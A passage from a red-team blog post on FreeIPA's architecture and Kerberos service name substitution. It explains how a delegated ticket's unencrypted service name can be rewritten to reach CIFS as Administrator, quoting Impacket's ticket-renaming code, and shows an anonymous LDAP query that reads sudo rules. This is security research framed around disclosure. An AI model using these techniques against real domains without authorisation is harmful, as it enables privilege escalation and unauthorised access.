---
team: red
title: "Lost in Another Realm"
description: "Testing Kerberos service name substitution on FreeIPA, why Impacket and NetExec struggle with it, and six findings we reported to Red Hat."
authors: [zavier]
---

When you hear "domain controller," you probably think of Microsoft's [Active Directory Domain Services (AD DS)](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/virtual-dc/active-directory-domain-services-overview). On an engagement in a Linux-heavy environment, you might also run into [Red Hat Identity Management (IdM)](https://access.redhat.com/products/identity-management). Its upstream project is [FreeIPA](https://www.freeipa.org/page/About.html).

A lot of what we know about Kerberos comes from Active Directory (AD). FreeIPA speaks the same protocol, so how much of that knowledge carries over? We tested service name substitution in our lab and got two different results on the same server. The server rejected the renamed ticket at first. Once we restored a missing key, it accepted the ticket.

We also look at why Impacket and NetExec struggle with FreeIPA and discuss six findings we reported to Red Hat. Attacks across the trust boundary are a topic of their own. In the [second part](/found-in-another-realm.html), we look for evidence of these tests in the server logs.

We'll start by explaining what FreeIPA is and how it's put together. If you already know that, skip to [Differing Implementations](#differing-implementations).

<div class="toc-container">
  <button class="toc-toggle" onclick="toggleToc()">Table of Contents</button>
  <div class="toc-content" id="tocContent">
    <ol>
      <li><a href="#what-is-freeipa">What is FreeIPA?</a></li>
      <li><a href="#who-uses-it">Who Uses It?</a></li>
      <li><a href="#why-not-just-join-the-ad-domain">Why Not Just Join the AD Domain?</a></li>
      <li>
        <a href="#trusting-active-directory">Trusting Active Directory</a>
        <ul>
          <li><a href="#one-way-or-two-way">One-Way or Two-Way?</a></li>
          <li><a href="#our-lab">Our Lab</a></li>
        </ul>
      </li>
      <li><a href="#how-freeipa-authenticates-users">How FreeIPA Authenticates Users</a></li>
      <li>
        <a href="#inside-a-freeipa-server">Inside a FreeIPA Server</a>
        <ul>
          <li><a href="#web-ui-and-api">Web UI and API</a></li>
          <li><a href="#389-directory-server">389 Directory Server</a></li>
          <li><a href="#kdc">KDC</a></li>
          <li><a href="#dogtag">Dogtag</a></li>
        </ul>
      </li>
      <li>
        <a href="#differing-implementations">Differing Implementations</a>
        <ul>
          <li><a href="#who-uses-which">Who Uses Which?</a></li>
          <li><a href="#service-name-substitution">Service Name Substitution</a></li>
          <li><a href="#mit-kerberos-and-heimdal">MIT Kerberos and Heimdal</a></li>
          <li><a href="#active-directory-and-freeipa">Active Directory and FreeIPA</a></li>
          <li><a href="#same-trick-another-realm">Same Trick, Another Realm</a></li>
          <li><a href="#the-missing-key">The Missing Key</a></li>
          <li><a href="#what-can-be-renamed-to-what">What Can Be Renamed to What?</a></li>
        </ul>
      </li>
      <li>
        <a href="#impacket-considerations">Impacket Considerations</a>
        <ul>
          <li><a href="#logged-in-then-crashed">Logged In, Then Crashed</a></li>
          <li><a href="#no-hashes-here">No Hashes Here</a></li>
          <li><a href="#the-missing-checksum">The Missing Checksum</a></li>
          <li><a href="#capital-letters-matter">Capital Letters Matter</a></li>
          <li><a href="#does-altservice-work-now">Does altservice Work Now?</a></li>
          <li><a href="#ldap-wants-an-envelope">LDAP Wants an Envelope</a></li>
          <li><a href="#the-error-is-20">The Error Is "20"</a></li>
          <li><a href="#across-the-trust">Across the Trust</a></li>
          <li><a href="#what-to-use-instead">What to Use Instead</a></li>
        </ul>
      </li>
      <li>
        <a href="#netexec-considerations">NetExec Considerations</a>
        <ul>
          <li><a href="#wrong-name-wrong-login">Wrong Name, Wrong Login</a></li>
          <li><a href="#logged-in-nothing-found">Logged In, Nothing Found</a></li>
          <li><a href="#answers-to-the-last-question">Answers to the Last Question</a></li>
          <li><a href="#a-protocol-of-its-own">A Protocol of Its Own</a></li>
        </ul>
      </li>
      <li>
        <a href="#dubious-findings">Dubious Findings</a>
        <ul>
          <li><a href="#anonymous-ad-lookups">Anonymous AD Lookups</a></li>
          <li><a href="#a-password-change-without-the-old-password">A Password Change Without the Old Password</a></li>
          <li><a href="#one-letter-passwords">One-Letter Passwords</a></li>
          <li><a href="#logged-out-still-in">Logged Out, Still In</a></li>
          <li><a href="#everyones-certificates">Everyone's Certificates</a></li>
          <li><a href="#a-star-in-the-filter">A Star in the Filter</a></li>
        </ul>
      </li>
      <li>
        <a href="#dont-trust-verify">Don't Trust, Verify</a>
        <ul>
          <li><a href="#cve-2024-2698">CVE-2024-2698</a></li>
        </ul>
      </li>
      <li><a href="#conclusions-and-related-work">Conclusions and Related Work</a></li>
    </ol>
  </div>
</div>

## What is FreeIPA?

FreeIPA gives Linux administrators a central place to manage users, groups, hosts, and access policies. In that respect, it's the Linux answer to Active Directory.

FreeIPA brings together several open-source projects.

- **[389 Directory Server](https://www.port389.org/)**: the LDAP directory that stores identities and policies
- **[MIT Kerberos](https://web.mit.edu/kerberos/)**: the Key Distribution Center (KDC), which authenticates clients and issues tickets
- **[Dogtag](https://www.dogtagpki.org/)**: the certificate authority (installed by default, but optional)
- **[BIND](https://www.isc.org/bind/)**: DNS (optional)
- **[SSSD](https://sssd.io/)**: the System Security Services Daemon, which handles identity lookups and authentication on enrolled hosts

If you've read the [previous post on Kerberos](../_posts/2025-07-16-kerberos-ldr.md), some of these names should look familiar.

## Who Uses It?

Red Hat ships a supported version of FreeIPA with Red Hat Enterprise Linux (RHEL) as [Red Hat Identity Management (IdM)](https://access.redhat.com/articles/1586893).

How common is it? We have better numbers for RHEL than for IdM. Two figures give a sense of RHEL's reach, though they measure different things.

- RHEL accounted for **79.2%** of paid Linux OS shipments for physical servers worldwide in 2023, according to [IDC figures cited by Red Hat](https://content-cdn.sessionboard.com/content/yLsqM4XQVWhkGRiiTATu_Red%20Hat%20Distributech%202025.pdf#page=12).
- In [TuxCare's 2025 report](https://tuxcare.com/wp-content/uploads/2025/02/TuxCare-Landscape-Report-2025.pdf#page=6), **38.35%** of respondents reported using RHEL and **40.75%** reported using Ubuntu.

Neither figure tells us how many organizations run IdM. For a public example of FreeIPA itself, look at [Fedora and CentOS accounts](https://docs.fedoraproject.org/en-US/fedora-accounts/history/). The two projects share a [FreeIPA backend](https://communityblog.fedoraproject.org/introducing-the-new-fedora-accounts/) and a self-service portal called [Noggin](https://github.com/fedora-infra/noggin).

## Why Not Just Join the AD Domain?

Even in a Red Hat shop, your users may already have AD accounts. Why manage a second set? With a direct join (`realm join`), AD users can sign in to a Linux machine with their existing accounts, subject to its access policy. We walked through an example in [A Long Distance Relationship with Kerberos](../_posts/2025-07-16-kerberos-ldr.md).

For a small fleet, that may be all you need. [Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/planning_identity_management/planning-integration-with-ad_planning-identity-management) suggests considering direct integration below roughly 30–50 systems and IdM above that range. It's a rule of thumb.

But what happens after login? [SSSD can use Group Policy](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/integrating_rhel_systems_directly_with_windows_active_directory/managing-direct-connections-to-ad_integrating-rhel-systems-directly-with-active-directory#applying-group-policy-object-access-control-in-rhel_managing-direct-connections-to-ad) to decide who can log in to a Linux host. That still leaves the question of what they can do with `sudo`. Storing sudo rules in AD requires [the sudoers schema](https://www.sudo.ws/docs/man/sudoers.ldap.man/#Sudoers_schema). Another option is to keep [local configuration files](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/windows_integration_guide/summary-direct) on each host.

Say the database team should only be able to run commands as `postgres` on the database servers.

![With AD, db01, db02 and db03 each keep their own sudoers file, and an outdated one on db03 still lets the dba group run commands as any user. With IdM, one rule applies to all three servers](../assets/img/lost-in-another-realm/sudo-rules.svg)

With local files, there's a copy to maintain on each server, and one outdated copy is enough to give the team root on `db03`. With IdM, it's [a single rule](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/managing_idm_users_groups_hosts_and_access_control_rules/granting-sudo-access-to-an-idm-user-on-an-idm-client_managing-users-groups-hosts) that applies to all three.

IdM does the same for [host-based access control (HBAC)](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/managing_idm_users_groups_hosts_and_access_control_rules/configuring-host-based-access-control-rules_managing-users-groups-hosts), which determines who can use which services on which hosts, and [SELinux user mappings](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/linux_domain_identity_authentication_and_policy_guide/selinux-mapping#about-selinux-maps), which associate login accounts with SELinux users. It also suits Linux teams that want to [stay in charge of access to their own systems](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/planning_identity_management/overview-of-identity-management-and-access-control-planning-identity-management#con_common-idm-customer-scenarios-and-their-solutions_overview-of-idm-and-access-control).

Of course, the team making this decision (or one very overworked engineer) also has to weigh [cost, compliance, and who manages what](https://www.redhat.com/en/blog/direct-or-indirect-question).

## Trusting Active Directory

How do you get centralized Linux policies without giving everyone a second account? FreeIPA can establish a [trust with an Active Directory forest](https://www.freeipa.org/page/Trusts.html). That lets AD users sign in to services in the FreeIPA realm, subject to the access rules there.

Here's one way to put the pieces together. We use Keycloak and midPoint for identity and access management (IAM) and Warpgate for privileged access management (PAM). Everything in this example is self-hosted.

<div class="steps" markdown="1">

![Active Directory on dc01 and FreeIPA on dc02 joined by a two-way forest trust, with bastion and sso as shared PAM and IAM services](../assets/img/lost-in-another-realm/minimal-enterprise.svg)

1. A user opens an SSH session through Warpgate
2. Warpgate sends them to Keycloak to sign in
3. Keycloak looks them up in AD DS or FreeIPA
4. Warpgate opens the session to `dc02`
5. The same login also works for Jenkins
6. midPoint governs who has access to each service
7. AD users can also authenticate directly to FreeIPA services across the trust

</div>

You're unlikely to run into this exact stack in production, but each role has a commercial equivalent:

| Role | In this setup | Commercial equivalent |
| --- | --- | --- |
| Single sign-on (IAM) | [Keycloak](https://www.keycloak.org/) | [Okta](https://www.okta.com/products/single-sign-on-workforce-identity/), [Microsoft Entra ID](https://www.microsoft.com/en-us/security/business/identity-access/microsoft-entra-id) |
| Identity governance (IAM) | [midPoint](https://docs.evolveum.com/midpoint/) | [SailPoint](https://www.sailpoint.com/products/identity-security-software/identity-iq) |
| Privileged access (PAM) | [Warpgate](https://github.com/warp-tech/warpgate) | [CyberArk](https://www.paloaltonetworks.com/idira/human/privileged-access-management) (now Idira) |

### One-Way or Two-Way?

Only the last example uses the trust. In our setup, Keycloak looks users up in each directory separately, so the sign-in through Warpgate works without it.

FreeIPA creates a [one-way trust by default](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/installing_trust_between_idm_and_ad/setting-up-a-trust_installing-trust-between-idm-and-ad#setting-up-a-trust-agreement-using-the-command-line_setting-up-a-trust). FreeIPA trusts AD, so AD users can access services on the Linux side. Some applications, such as SQL Server on RHEL, need S4U2Self or S4U2Proxy to work across the trust. [Red Hat requires a two-way trust for that case](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html-single/installing_trust_between_idm_and_ad/index).

Does that mean FreeIPA users can sign in to Windows? No. They can authenticate to AD, but FreeIPA lacks the Global Catalog service needed for most AD access checks. That's why Red Hat describes the two configurations as [nearly functionally equivalent](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/planning_identity_management/planning-a-cross-forest-trust-between-idm-and-ad_planning-identity-management#one-way-trusts-and-two-way-trusts_planning-a-cross-forest-trust-between-idm-and-ad).

### Our Lab

Our lab follows the diagram above. A router connects three subnets, one for each DNS domain. We've outlined the two servers we'll refer to most often.

![The lab network, with Active Directory hosts in 10.5.10.0/24, shared services in 10.5.15.0/24, and FreeIPA hosts in 10.5.20.0/24, all behind one router](../assets/img/lost-in-another-realm/lab-network.svg)

| Host | Domain | IP address | Runs |
| --- | --- | --- | --- |
| `dc01` | internal.xenon.com | 10.5.10.3 | AD DS and DNS for the lab |
| `srv01` | internal.xenon.com | 10.5.10.10 | AD domain member |
| `bastion` | intranet.xenon.com | 10.5.15.3 | Warpgate |
| `sso` | intranet.xenon.com | 10.5.15.5 | Keycloak and midPoint |
| `ci01` | dev.xenon.com | 10.5.20.3 | Jenkins, enrolled in FreeIPA |
| `dc02` | dev.xenon.com | 10.5.20.4 | FreeIPA, in a container |
| `dev01` | dev.xenon.com | 10.5.20.5 | PostgreSQL, enrolled in FreeIPA |

`dc01` and `srv01` run Windows Server 2022, and the rest run Debian 13.

We have two Kerberos realms with a two-way trust between them. In this lab, `intranet.xenon.com` is just a DNS zone. We haven't joined its hosts to either realm.

| Realm | KDC | Users in this post |
| --- | --- | --- |
| `INTERNAL.XENON.COM` | `dc01` | `kc-reader`, `labadmin` |
| `DEV.XENON.COM` | `dc02` | `admin` and two regular users (`auditor` and `gatari-test`) |

Unless we say otherwise, we issued the commands from a Kali machine connected to the lab over a VPN. We added the hostnames to its `/etc/hosts` file so we could use the names in the Kerberos service principals.

> We use these domain names only inside our lab. The lab is unaffiliated with the public `xenon.com` domain.

## How FreeIPA Authenticates Users

> We assume you're familiar with Kerberos and Microsoft's S4U2Self and S4U2Proxy extensions. If you'd like a refresher, these are good places to start.
>
> - [Designing an Authentication System](https://web.mit.edu/kerberos/dialogue.html): why Kerberos works the way it does, told as a dialogue
> - [Kerberos in Active Directory](https://en.hackndo.com/kerberos/): the tickets and how they're exchanged
> - [Kerberos Delegation](https://en.hackndo.com/constrained-unconstrained-delegation/): how a service can act on behalf of a user
> - [MS-SFU](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/3bff5864-8135-400e-bdd9-33b552051d94): Microsoft's specification for S4U2Self and S4U2Proxy

Here's a [simplified view](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html-single/configuring_authentication_and_authorization_in_rhel/index#con_data-flow-when-authenticating-as-a-user-with-sssd-in-idm_assembly_troubleshooting-authentication-with-sssd-in-idm) of an online login by a FreeIPA user on an enrolled Linux host.

<div class="steps" markdown="1">

![A user logs in to dev01, where SSSD talks to the KDC and 389 Directory Server on dc02. Dogtag issues certificates that the KDC can accept instead of a password](../assets/img/lost-in-another-realm/freeipa-login.svg)

1. The host passes the login request to SSSD
2. SSSD asks the KDC for a ticket-granting ticket (TGT)
3. The KDC looks up the user in 389 Directory Server
4. SSSD receives the TGT, which is then used for single sign-on
5. SSSD checks the HBAC rules to see if the user is allowed in
6. For smart card login, the user can authenticate with a certificate issued earlier by Dogtag

</div>

The KDC [reads principal records from 389 Directory Server](https://www.freeipa.org/page/Kerberos.html). Dogtag can issue [smart card certificates](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/managing_smart_card_authentication/configuring-idm-for-smart-card-auth_managing-smart-card-authentication) before the user signs in. The KDC validates the certificate during login. For an AD user, an AD domain controller handles the initial Kerberos authentication.

## Inside a FreeIPA Server

Administrators manage FreeIPA through the Web UI or the `ipa` command. We'll follow a request through [FreeIPA 4.13.4](https://github.com/freeipa/freeipa/tree/release-4-13-4). We've marked omissions in the source excerpts with `# ...`.

<div class="steps" markdown="1">

![A request from a user passes through the Web UI and API on dc02, which then talks to the KDC, 389 Directory Server and Dogtag](../assets/img/lost-in-another-realm/freeipa-api.svg)

1. A user signs in to the API with a Kerberos ticket or a password
2. The API asks the KDC for a directory ticket on the user's behalf
3. The API reads and changes the directory as that user
4. Certificate requests are passed on to Dogtag

</div>

### Web UI and API

The Web UI is a JavaScript application that sends requests to [FreeIPA's JSON-RPC API](https://www.freeipa.org/page/Web_UI.html). Signing in starts a session, and that session can only do what the user behind it is allowed to do. The API uses constrained delegation (S4U2Proxy) to act on the user's behalf. Here's the relevant Apache configuration.

[install/share/ipa.conf.template *L79–L95*](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/ipa.conf.template#L79-L95)
{: .code-source}

```apache
<Location "/ipa">
  AuthType GSSAPI
  # ...
  SessionCookieName ipa_session path=/ipa;httponly;secure;SameSite=strict;
  # ...
  GssapiUseS4U2Proxy on
```

According to FreeIPA's [design documentation](https://www.freeipa.org/page/V4/Service_Constraint_Delegation.html), this "eliminates the need for the user to delegate their full TGT". When you sign in with a password, the server obtains a TGT itself. It uses that TGT to start the session and then deletes it. Subsequent requests use S4U2Proxy as usual.

[ipaserver/rpcserver.py *L1176–L1204*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/rpcserver.py#L1176-L1204)
{: .code-source}

```python
def kinit(self, principal, password, ccache_name, use_armor=True):
    # ...
        kinit_password(
            unicode(principal),
            password,
            ccache_name,
            # ...
```

The delegation is limited to LDAP and CIFS, through a rule stored in the directory:

[install/share/bootstrap-template.ldif *L206–L214*](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/bootstrap-template.ldif#L206-L214)
{: .code-source}

```yaml
dn: cn=ipa-http-delegation,cn=s4u2proxy,cn=etc,$SUFFIX
# ...
memberPrincipal: HTTP/$HOST@$REALM
ipaAllowedTarget: cn=ipa-ldap-delegation-targets,cn=s4u2proxy,cn=etc,$SUFFIX
ipaAllowedTarget: cn=ipa-cifs-delegation-targets,cn=s4u2proxy,cn=etc,$SUFFIX
```

In AD, a limit like this can be sidestepped by renaming the ticket. [Differing Implementations](#differing-implementations) shows when that works on FreeIPA, and [CVE-2024-2698](#cve-2024-2698) is a case where FreeIPA didn't enforce the limit at all.

These are the main endpoints, as defined in the [API server](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/rpcserver.py) and [Apache configuration](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/ipa.conf.template):

| Endpoint | Used for |
| --- | --- |
| `/ipa/ui/` | The Web UI itself |
| `/ipa/session/login_kerberos` | Signing in with a Kerberos ticket |
| `/ipa/session/login_password` | Signing in with a password |
| `/ipa/session/login_x509` | Signing in with a client certificate |
| `/ipa/session/json` | API requests, using the `ipa_session` cookie |
| `/ipa/json`, `/ipa/xml` | API requests, using a Kerberos ticket directly |
| `/ipa/session/change_password` | Changing a password |
| `/ipa/session/sync_token` | Synchronizing an OTP token |

### 389 Directory Server

389 Directory Server enforces much of FreeIPA's access policy. Some user attributes are publicly readable. Others require authentication or specific privileges. Directory plugins also enforce password policies and account lockouts.

Here are some read permissions on our lab server. The locations are relative to the domain's base distinguished name (DN).

| Data | Location | Readable by |
| --- | --- | --- |
| Names, usernames, UIDs, home directories | `cn=users,cn=accounts` | Anyone |
| Group memberships, security identifiers (SIDs), SSH public keys | `cn=users,cn=accounts` | Any authenticated user |
| [HBAC rules](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/hbacrule.py#L151-L153) | `cn=hbac` | Any authenticated user |
| [Sudo rules](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/sudorule.py#L173-L175) | `cn=sudorules,cn=sudo` | Any authenticated user |
| Failed login counts | `cn=users,cn=accounts` | User administrators |
| [Sudo rules, compatibility copy](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/sudorule.py#L189-L201) | `ou=sudoers` | Anyone |
| [POSIX group members, compatibility copy](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/group.py#L339-L348) | `cn=groups,cn=compat` | Anyone |

The last two rows are there because FreeIPA also publishes enabled sudo rules and group members in an older format for legacy clients, and that copy can be read without logging in. On our lab server, an anonymous search returned the sudo rule for `admins`:

```plaintext
$ ldapsearch -x -LLL -H ldap://dc02.dev.xenon.com -b ou=sudoers,dc=dev,dc=xenon,dc=com
# ...
dn: cn=admins_all,ou=sudoers,dc=dev,dc=xenon,dc=com
sudoUser: %admins
sudoHost: ALL
sudoCommand: ALL
# ...
```

Access to SIDs depends on the version. [FreeIPA 4.13.4](https://www.freeipa.org/release-notes/4-13-4.html) restricted reads of user and group SIDs to authenticated clients. The release also includes an [update for existing installations](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/updates/21-deny-anonymous-sid-read.update).

Each permission is defined with a bind rule, where `anonymous` means that no login is needed:

[ipaserver/plugins/user.py *L202–L214*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/user.py#L202-L214)
{: .code-source}

```python
'System: Read User Standard Attributes': {
    'replaces_global_anonymous_aci': True,
    'ipapermbindruletype': 'anonymous',
    'ipapermright': {'read', 'search', 'compare'},
    # ...
    'ipapermdefaultattr': {
        'objectclass', 'cn', 'sn', 'description', 'title', 'uid',
        'displayname', 'givenname', 'initials', 'manager', 'gecos',
        'gidnumber', 'homedirectory', 'loginshell', 'uidnumber',
    },
},
```

### KDC

FreeIPA uses MIT Kerberos with a [custom backend](https://www.freeipa.org/page/Kerberos.html) that stores principal data in the directory. Users, hosts, and services all have a Kerberos identity here, which is what makes single sign-on work across all of them.

| Detail | Value |
| --- | --- |
| Access | [88 over TCP and UDP](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/kdc.conf.template), or [`/KdcProxy`](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/ipa-kdc-proxy.conf.template) over HTTPS |
| Backend | `ipadb.so`, connected to the directory through a [local LDAPI socket](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-kdb/ipa_kdb.c#L99-L131) |
| Read per principal | [`krbPrincipalName`, `krbPrincipalKey`, and `krbTicketFlags`](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-kdb/ipa_kdb_principals.c#L51-L70), among others |
| Pre-authentication | [Always required for users](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-kdb/ipa_kdb.h#L101-L108), and on by default for services |

The `kdc.conf` template sets the TCP and UDP ports and enables pre-authentication by default for new principals.

[install/share/kdc.conf.template *L1–L15*](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/kdc.conf.template#L1-L15)
{: .code-source}

```ini
[kdcdefaults]
 kdc_ports = 88
 kdc_tcp_ports = 88
# ...
[realms]
 $REALM = {
# ...
  default_principal_flags = +preauth
```

### Dogtag

When installed, Dogtag acts as FreeIPA's certificate authority. It can [issue and revoke certificates](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html-single/managing_certificates_in_idm/index) for users, hosts, and services. What goes into a certificate is defined by [certificate profiles](https://www.freeipa.org/page/V4/Certificate_Profiles.html).

It sits behind the same Apache server, which [decides whether a client certificate is needed](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/ipa-pki-proxy.conf.template):

| Path | Used for | Client certificate |
| --- | --- | --- |
| `/ca/ee/ca/` | Requesting certificates, fetching the CRL | Not requested |
| `/ca/agent/ca/` | Viewing and revoking certificates | Required |
| `/ca/rest/`, `/ca/v1/`, `/ca/v2/` | REST API | Optional |
| `/ca/ocsp` | Certificate status | Not requested |
| `/acme` | Automated certificates (ACME) | Not requested |

For example, this is what protects the agent paths:

[install/share/ipa-pki-proxy.conf.template *L22–L25*](https://github.com/freeipa/freeipa/blob/release-4-13-4/install/share/ipa-pki-proxy.conf.template#L22-L25)
{: .code-source}

```apache
<LocationMatch "^/ca/agent/ca/displayBySerial|^/ca/agent/ca/doRevoke|...">
    # ...
    SSLVerifyClient require
    ProxyPassMatch ajp://localhost:$DOGTAG_PORT $DOGTAG_AJP_SECRET
```

The FreeIPA API authenticates to Dogtag with its registration authority (RA) agent certificate, stored in `/var/lib/ipa/ra-agent.pem`. The REST endpoint accepts connections without a client certificate, but the certificate identifies FreeIPA as an RA agent.

[ipaserver/plugins/dogtag.py *L580–L582*](https://github.com/freeipa/freeipa/blob/release-4-13-4/ipaserver/plugins/dogtag.py#L580-L582)
{: .code-source}

```python
self.pki_client.set_client_auth(
    client_cert=paths.RA_AGENT_PEM,
    client_key=paths.RA_AGENT_KEY)
```

## Differing Implementations

[RFC 4120](https://www.rfc-editor.org/rfc/rfc4120) defines the core Kerberos protocol. Microsoft documents [S4U2Self and S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/3bff5864-8135-400e-bdd9-33b552051d94), [resource-based constrained delegation](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/0b4d13c4-d459-4598-8f08-1584ca1e24c9), and the [Privilege Attribute Certificate (PAC)](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/166d8064-c863-41e1-9c23-edaaa5f36962) in separate specifications. The PAC carries authorization data, including group memberships. [MIT Kerberos also supports S4U](https://web.mit.edu/kerberos/krb5-1.21/doc/appdev/gssapi.html#constrained-delegation-s4u), and FreeIPA uses that support.

Other extensions have their own RFCs, including [PKINIT](https://www.rfc-editor.org/rfc/rfc4556.html), [FAST](https://www.rfc-editor.org/rfc/rfc6113.html), and [name canonicalization](https://www.rfc-editor.org/rfc/rfc6806.html). We'll come back to the differences in [Don't Trust, Verify](#dont-trust-verify).

The delegation rule from earlier is only [checked by the KDC](https://github.com/freeipa/freeipa/blob/release-4-13-4/daemons/ipa-kdb/ipa_kdb_delegation.c#L222) when a ticket is requested. What happens after that goes back to the RFC, and not every implementation does the same thing.

### Who Uses Which?

MIT Kerberos and [Heimdal](https://github.com/heimdal/heimdal) are the two main open-source implementations. Microsoft doesn't use either, and instead [wrote its own](https://learn.microsoft.com/en-us/archive/blogs/gduthie/kerberos-flaw-found-but-no-impact-on-windows) that follows the same RFC, with [some differences and extensions](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-kile/2a32282e-dd48-4ad9-a542-609804b02cc9):

| Implementation | Used by |
| --- | --- |
| Microsoft's own | Windows and AD |
| MIT Kerberos | [FreeIPA](https://www.freeipa.org/page/Kerberos.html) and [Samba on Fedora](https://src.fedoraproject.org/rpms/samba/blob/rawhide/f/samba.spec) |
| Heimdal | [Samba, unless built otherwise](https://github.com/samba-team/samba/blob/samba-4.23.0/wscript#L371-L399) |

### Service Name Substitution

Constrained delegation is meant to limit the damage when a service is compromised. If `web01` in an AD domain can only act as other users towards the time service on `dc01`, that shouldn't be of much use to an attacker. However, they can still turn it into access to CIFS, and with it the server's files:

<div class="steps" markdown="1">

![web01 asks the KDC on dc01 for a ticket to time/dc01, renames it to cifs/dc01, and sends it to CIFS on the same server, which has the same key](../assets/img/lost-in-another-realm/service-name-steps.svg)

1. `web01` asks for a ticket to `time/dc01` on behalf of Administrator
2. The delegation rule allows it, so the KDC sends back a ticket
3. `web01` changes the name on the ticket to `cifs/dc01`
4. The renamed ticket is sent to CIFS instead
5. CIFS has the same key, so it can decrypt the ticket and sees Administrator

</div>

This is a [known example](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html), and assumes that `web01` can get a [forwardable ticket](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9f44-e1453be7af5a) for Administrator, such as when protocol transition is enabled (the linked post gets one through resource-based constrained delegation instead). It doesn't work on users who are marked as [sensitive](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/useraccountcontrol-manipulate-account-properties) or in the Protected Users group, as they can't be delegated.

It's possible because of how a ticket is structured. The name of the service (`sname`), or the [service principal name (SPN)](https://learn.microsoft.com/en-us/windows/win32/ad/service-principal-names) in AD, is outside the encrypted part (`enc-part`):

[RFC 4120 *Section 5.3*](https://www.rfc-editor.org/rfc/rfc4120#section-5.3)
{: .code-source}

```c
Ticket          ::= [APPLICATION 1] SEQUENCE {
        tkt-vno         [0] INTEGER (5),
        realm           [1] Realm,
        sname           [2] PrincipalName,
        enc-part        [3] EncryptedData -- EncTicketPart
}
```

Everything the service relies on is inside `enc-part`. It's encrypted with the service's key, which in AD belongs to the account that the SPN resolves to. Once decrypted, it's called an `EncTicketPart`:

[RFC 4120 *Section 5.3*](https://www.rfc-editor.org/rfc/rfc4120#section-5.3)
{: .code-source}

```c
EncTicketPart   ::= [APPLICATION 3] SEQUENCE {
        flags                   [0] TicketFlags,
        key                     [1] EncryptionKey,
        crealm                  [2] Realm,
        cname                   [3] PrincipalName,
        transited               [4] TransitedEncoding,
        authtime                [5] KerberosTime,
        starttime               [6] KerberosTime OPTIONAL,
        endtime                 [7] KerberosTime,
        renew-till              [8] KerberosTime OPTIONAL,
        caddr                   [9] HostAddresses OPTIONAL,
        authorization-data      [10] AuthorizationData OPTIONAL
}
```

These are the fields that matter most, and what they look like in AD:

| Field | Purpose | In AD |
| --- | --- | --- |
| `key` | Session key shared by the user and the service | Same |
| `crealm`, `cname` | Who the user is | Domain and username |
| `starttime`, `endtime` | When the ticket is valid | Same |
| `authorization-data` | What the user is allowed to do | [PAC](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/c38cc307-f3e6-4ed4-8c81-dc550d96223c), with the user's groups |

There's no `sname` in that list, so whoever holds the ticket can edit the one outside without breaking anything. This is all that Impacket's `-altservice` does, which we used in a [previous post](../_posts/2025-05-27-sincon-2025-adcs-relay.md):

[impacket/examples/getST.py *L147–L151*](https://github.com/fortra/impacket/blob/b2a46ae1/examples/getST.py#L147-L151)
{: .code-source}

```python
# the values are changed in the ticket
decodedST['ticket']['sname']['name-string'][0] = new_service_class
decodedST['ticket']['sname']['name-string'][1] = new_service_hostname
decodedST['ticket']['realm'] = new_service_realm
ticket = encoder.encode(decodedST)
```

Nothing afterwards is required to catch this:

- **The KDC** has already done its check, and never sees the new name
- **The RFC** says to [decrypt the ticket with the service's key](https://www.rfc-editor.org/rfc/rfc4120#section-3.2.3), but doesn't mention comparing `sname`
- **Microsoft's [ticket signature](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/76c10ef5-de76-44bf-b208-0d8750fc2edd)** only covers the encrypted part

The one requirement is that the receiving service holds the key that the ticket was encrypted with, and tries it. In AD, that means both services run under the same account. When Alberto Solino reported this, [Microsoft replied](https://web.archive.org/web/20190524070529/https://www.secureauth.com/blog/kerberos-delegation-spns-and-more) that it's expected: "If a front-end service is granted permission to delegate to host/foo then it is also able to delegate to http/foo."

### MIT Kerberos and Heimdal

On Windows, a service normally uses the key of the account it runs as. On Linux, keys are usually stored in a [keytab](https://web.mit.edu/kerberos/krb5-1.21/doc/basic/keytab_def.html), which can hold several of them, so something has to choose which one to try. If the application doesn't specify a name, MIT Kerberos tries all of them:

